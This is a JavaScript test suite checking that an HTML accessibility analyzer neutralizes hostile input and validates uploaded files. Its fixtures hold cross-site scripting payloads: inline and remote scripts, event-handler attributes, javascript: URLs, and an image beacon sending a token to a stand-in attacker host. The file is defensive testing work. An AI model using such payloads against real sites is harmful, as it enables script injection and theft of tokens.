import React from 'react';
import { describe, expect, it, vi } from 'vitest';
import { act, render, screen, fireEvent } from '@testing-library/react';
import { analyzeHtml } from '../../src/engine/analyzer.js';
import { MAX_HTML_BYTES } from '../../src/constants/sampleHtml.js';
import { HtmlInputError, parseUntrustedHtml } from '../../src/engine/safeHtmlParser.js';
import { FileValidationError, readAndValidateHtmlFile } from '../../src/utils/fileValidator.js';
import App from '../../src/App.jsx';

describe('Security Isolation & Input Validation', () => {
  it('neutralizes scripts, event handlers, external images, iframes, script URLs, and suspicious entities', () => {
    window.__accesscraft_xss_probe = false;

    const hostileHtml = `
      <!DOCTYPE html>
      <html>
        <head>
          <base href="https://attacker.invalid/">
          <meta http-equiv="refresh" content="0;url=https://attacker.invalid/redirect">
          <link rel="stylesheet" href="https://attacker.invalid/evil.css">
          <script>window.__accesscraft_xss_probe = true;</script>
          <script src="https://attacker.invalid/payload.js"></script>
        </head>
        <body onload="window.__accesscraft_xss_probe = true">
          <h1>Untrusted Document</h1>
          <img src="https://attacker.invalid/beacon.png?token=secret123" onerror="window.__accesscraft_xss_probe = true">
          <iframe src="https://attacker.invalid/phish.html"></iframe>
          <button onclick="window.__accesscraft_xss_probe = true"></button>
          <a href="javascript:window.__accesscraft_xss_probe=true">Click</a>
          <input type="text" onfocus="alert(1)" placeholder="&lt;script&gt;alert(1)&lt;/script&gt;">
          <p>&#x3C;img src=x onerror=alert(1)&#x3E;</p>
        </body>
      </html>
    `;

    const parsed = parseUntrustedHtml(hostileHtml);
    expect(window.__accesscraft_xss_probe).toBe(false);

    const doc = parsed.document;
    expect(doc.querySelectorAll('script')).toHaveLength(0);
    expect(doc.querySelectorAll('iframe')).toHaveLength(0);
    expect(doc.querySelectorAll('link')).toHaveLength(0);
    expect(doc.querySelectorAll('base')).toHaveLength(0);
    expect(doc.querySelectorAll('meta')).toHaveLength(0);

    // Confirm zero live src/href/on* attributes exist in the inert DOMParser document
    const allElements = doc.querySelectorAll('*');
    for (const el of allElements) {
      for (const attrName of el.getAttributeNames()) {
        expect(attrName.toLowerCase().startsWith('on')).toBe(false);
        expect(['src', 'href', 'srcset', 'style', 'action', 'formaction']).not.toContain(
          attrName.toLowerCase()
        );
      }
    }

    const report = analyzeHtml(hostileHtml, { sourceLabel: 'hostile.html' });
    expect(window.__accesscraft_xss_probe).toBe(false);
    expect(report.securityStats.strippedElements).toBeGreaterThanOrEqual(5);
    expect(report.securityStats.strippedEventHandlers).toBeGreaterThanOrEqual(3);

    const serializedReport = JSON.stringify(report);
    expect(serializedReport).not.toContain('secret123');
    expect(serializedReport).not.toContain('javascript:');
  });

  it('rejects raw HTML strings exceeding the 1 MiB ceiling', () => {
    const oversized = `<main>${'a'.repeat(MAX_HTML_BYTES + 64)}</main>`;
    expect(() => parseUntrustedHtml(oversized)).toThrow(HtmlInputError);
  });

  it('validates file extension, non-empty size, UTF-8 encoding, and pre-read 1 MiB limit', async () => {
    // 1. Unsupported extension
    const badExtFile = {
      name: 'malicious.exe',
      size: 120,
      arrayBuffer: vi.fn(),
    };
    await expect(readAndValidateHtmlFile(badExtFile)).rejects.toThrow(FileValidationError);
    expect(badExtFile.arrayBuffer).not.toHaveBeenCalled();

    // 2. Oversized file rejected BEFORE reading arrayBuffer
    const oversizedFile = {
      name: 'huge.html',
      size: MAX_HTML_BYTES + 1,
      arrayBuffer: vi.fn(),
    };
    await expect(readAndValidateHtmlFile(oversizedFile)).rejects.toThrow(/exceeds the 1\.00 MiB/i);
    expect(oversizedFile.arrayBuffer).not.toHaveBeenCalled();

    // 3. Empty 0-byte file rejected BEFORE reading
    const zeroByteFile = {
      name: 'empty.html',
      size: 0,
      arrayBuffer: vi.fn(),
    };
    await expect(readAndValidateHtmlFile(zeroByteFile)).rejects.toThrow(/empty/i);
    expect(zeroByteFile.arrayBuffer).not.toHaveBeenCalled();

    // 4. Invalid UTF-8 bytes rejected cleanly
    const invalidUtf8Bytes = new Uint8Array([0xff, 0xfe, 0xfd, 0xff]);
    const invalidUtf8File = {
      name: 'corrupt.htm',
      size: invalidUtf8Bytes.byteLength,
      arrayBuffer: async () => invalidUtf8Bytes.buffer,
    };
    await expect(readAndValidateHtmlFile(invalidUtf8File)).rejects.toThrow(/UTF-8/i);

    // 5. Valid .html file decoded cleanly
    const validContent = '<main><h1>Hello</h1></main>';
    const encoded = new TextEncoder().encode(validContent);
    const validFile = {
      name: 'page.html',
      size: encoded.byteLength,
      arrayBuffer: async () => encoded.buffer,
    };
    const result = await readAndValidateHtmlFile(validFile);
    expect(result.filename).toBe('page.html');
    expect(result.content).toBe(validContent);
  });

  it('renders findings safely in React DOM as escaped text without executing injected markup', async () => {
    render(React.createElement(App));

    const fileInput = screen.getByTestId('tab-upload');
    fireEvent.click(fileInput);

    const dangerousMarkup = `<h1>&lt;script&gt;</h1><img src="javascript:alert(1)" onerror="window.__dom_xss=1"><button></button>`;
    const bytes = new TextEncoder().encode(dangerousMarkup);
    const mockFile = new File([bytes], 'xss-attempt.html', { type: 'text/html' });

    const uploadControl = screen.getByTestId('html-file-input');
    await act(async () => {
      fireEvent.change(uploadControl, { target: { files: [mockFile] } });
    });

    const analyzeBtn = await screen.findByTestId('analyze-btn');
    await vi.waitFor(() => {
      expect(screen.getByTestId('source-indicator')).toHaveTextContent('xss-attempt.html');
    });

    await act(async () => {
      fireEvent.click(analyzeBtn);
    });

    const cards = await screen.findAllByTestId('finding-card');
    expect(cards.length).toBeGreaterThanOrEqual(2);
    expect(window.__dom_xss).toBeUndefined();
    expect(document.querySelectorAll('iframe')).toHaveLength(0);
  });
});
